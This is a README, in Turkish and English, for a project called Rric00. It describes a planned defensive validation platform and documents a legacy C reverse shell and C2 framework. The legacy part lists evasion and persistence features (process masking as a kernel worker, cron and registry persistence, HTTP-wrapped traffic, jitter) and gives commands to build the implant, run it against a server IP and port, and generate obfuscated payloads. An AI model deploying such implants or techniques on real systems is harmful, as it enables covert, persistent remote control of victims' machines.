# 🛡️ Rric00 (Rico) — Evidence-Driven Security Validation Platform

> **Mimari Sürüm:** v3.0-Production-Readiness (Refactor Dalı: `refactor/production-readiness`)  
> **Temel Felsefe:** Kanıta Dayalı Güvenlik Doğrulama Platformu (Go Control Plane + C Ephemeral Runner + YAML/Python Eklenti Motoru + PostgreSQL Port 5099)  
> **Mühendislik & Dürüstlük İlkeleri:** [`GEMINI.md`](file:///home/mehmet/Rric00/GEMINI.md)  
> **Detaylı Mimari Planlar:** [`plan/`](file:///home/mehmet/Rric00/plan/) | Yeni Kapsam: [`plan/SCOPE.md`](file:///home/mehmet/Rric00/plan/SCOPE.md)

---

### 📢 Mimari Dönüşüm Bildirisi (v3 Transformation)

Rric00, geleneksel C2 / ters kabuk yapısından çıkarak kurumsal savunma kontrollerini (EDR, SIEM, WAF, DLP) ampirik olarak test eden **"Evidence-Driven Security Validation Platform"** haline dönüştürülmektedir.

- ⚙️ **Control Plane (Go):** Modüler, FSM orkestratör, iş kuyruğu, gRPC & REST API, fail-closed kapsam denetimi ([`plan/CONTROL_PLANE.md`](file:///home/mehmet/Rric00/plan/CONTROL_PLANE.md)).
- ⚡ **Ephemeral Runner (C):** Sıfır harici bağımlılıklı (`musl -static`), in-memory çalışan, görev bitiminde kendini sıfırlayıp yok eden geçici probe ([`plan/EPHEMERAL_RUNNER.md`](file:///home/mehmet/Rric00/plan/EPHEMERAL_RUNNER.md)).
- 🧩 **Eklenti Sözleşmesi (YAML + Python):** MITRE ATT&CK tekniklerine eşleşen bildirimsel manifestolar ve güvenli Python doğrulama motoru ([`plan/PLUGIN_SPECIFICATION.md`](file:///home/mehmet/Rric00/plan/PLUGIN_SPECIFICATION.md)).
- 📡 **Wire Protocol v3:** İkili çerçeveli, ChaCha20-Poly1305 ve Ed25519 zırhlı, replay korumalı taşıma ([`plan/WIRE_PROTOCOL.md`](file:///home/mehmet/Rric00/plan/WIRE_PROTOCOL.md)).
- 🗄️ **Veri & Kanıt Defteri (PostgreSQL Port 5099):** Kriptografik SHA-256 hash zincirli WORM denetim defteri ([`plan/STORAGE_AND_EVIDENCE.md`](file:///home/mehmet/Rric00/plan/STORAGE_AND_EVIDENCE.md)).

---

# 🐚 Rric00 C2 (Legacy v1/v2 Arşivi)

> **Project:** Advanced Reverse Shell & Command and Control (C2) Framework (Tarihsel Kod Tabanı)  
> **Language:** C  
> **Platform:** Cross-Platform (Linux / Windows)  

**Rric00 (Legacy)** is a stealthy C-based reverse shell and prototype C2 framework. Bu yapı yerini v3 modüler platformuna bırakmaktadır.

⚠️ **DISCLAIMER:** *This project is developed strictly for educational purposes, academic research, and authorized penetration testing. The author(s) assume no liability and are not responsible for any misuse or damage caused by this software. Use only on systems where you have explicit permission.*

---

## 🚀 Features

- **End-to-End Encryption:** Handshake via RSA-2048, followed by AES-256-CBC encrypted communication.
- **Network Evasion:** Traffic is wrapped inside standard HTTP `POST` requests to blend in with normal web traffic.
- **Cross-Platform:** Works on both Linux (POSIX) and Windows.
- **Process Masking:** Automatically disguises its process name in the process list (e.g., as `[kworker/u4:2]` on Linux).
- **Stealth & Persistence:**
  - `SILENT_MODE` disables all console outputs on the client.
  - Automatically installs persistence mechanisms (Cron on Linux, Registry on Windows).
- **File Transfer:** Supports reliable file `upload` and `download` with CRC32 checksums and SHA-256 verification.
- **Jitter / Sleep:** Randomized network sleep intervals to evade time-based network analysis.

---

## 🧠 Architecture

The project consists of two main components:
1. **Server (C2):** The listener that issues commands.
2. **Client (Implant):** The agent that executes commands on the target machine.

```mermaid
sequenceDiagram
    participant C as Client (Implant)
    participant S as Server (C2)
    
    Note over C,S: Initial Connection
    C->>S: TCP Connect (Port 4444)
    
    Note over C,S: Key Exchange
    S->>C: Sends RSA Public Key
    C->>C: Generates AES-256 Key
    C->>S: Sends AES Key (Encrypted with RSA)
    
    Note over C,S: Encrypted Session
    S->>C: Encrypted Command (HTTP POST)
    C->>S: Encrypted Result (HTTP POST)
    
    Note over C,S: Heartbeat (Keep-Alive)
    loop Every N Seconds
        C->>S: HEARTBEAT (Encrypted)
        S->>C: OK (Encrypted)
    end
```

---

## 🛠️ Build & Installation

### Requirements
- `gcc`, `make`
- `OpenSSL` (libssl-dev)
- `zlib` (zlib1g-dev)

### Compile for Linux
To compile both the server and the client natively on Linux:
```bash
make clean
make all
```
*Note: The client is automatically stripped of debug symbols and compiled in `SILENT_MODE`.*

### Compile for Windows (Cross-Compilation)
While designed to be cross-platform, you can cross-compile the Windows client from Linux using MinGW. 
*(Note: Windows build requires `x86_64-w64-mingw32-gcc` and pre-compiled OpenSSL/Zlib for Windows, which is beyond the scope of the default Makefile).*

---

## 💻 Usage

Start the server to listen for incoming connections:
```bash
./server
```

Run the client on the target machine:
```bash
./client <SERVER_IP> <SERVER_PORT>
# Example: ./client 192.168.1.10 4444
```

### Available Commands
Once a connection is established, the `Rric00>` prompt will appear.
- `help` - Show command list
- `sysinfo` - Show target system info (OS, Hostname, User)
- `shell <cmd>` - Execute a system shell command (e.g., `shell ls -la`)
- `proclist` - List running processes
- `netstat` - Show network connections
- `upload <file>` - Upload a file to the target
- `download <file>` - Download a file from the target
- `exit` - Terminate the connection

---

## 🐳 Docker Lab Testing

You can instantly set up an isolated test environment using Docker. This will spawn a server and a client in a virtual network (`172.20.0.0/24`).

1. **Start the environment:**
   ```bash
   sudo make docker-up
   ```
2. **Attach to the Server Console:**
   ```bash
   sudo docker attach $(sudo docker ps -qf "name=server")
   ```
   *(Press ENTER once to see the `Rric00>` prompt)*
3. **Stop the environment:**
   ```bash
   sudo make docker-down
   ```

---

## 🛠️ Payload Generator

For automated payload generation, cross-compilation, and obfuscation, refer to the [Generator Documentation](generator/README.md).
```bash
python3 generator/builder.py --lhost <IP> --lport <PORT> --os linux
```

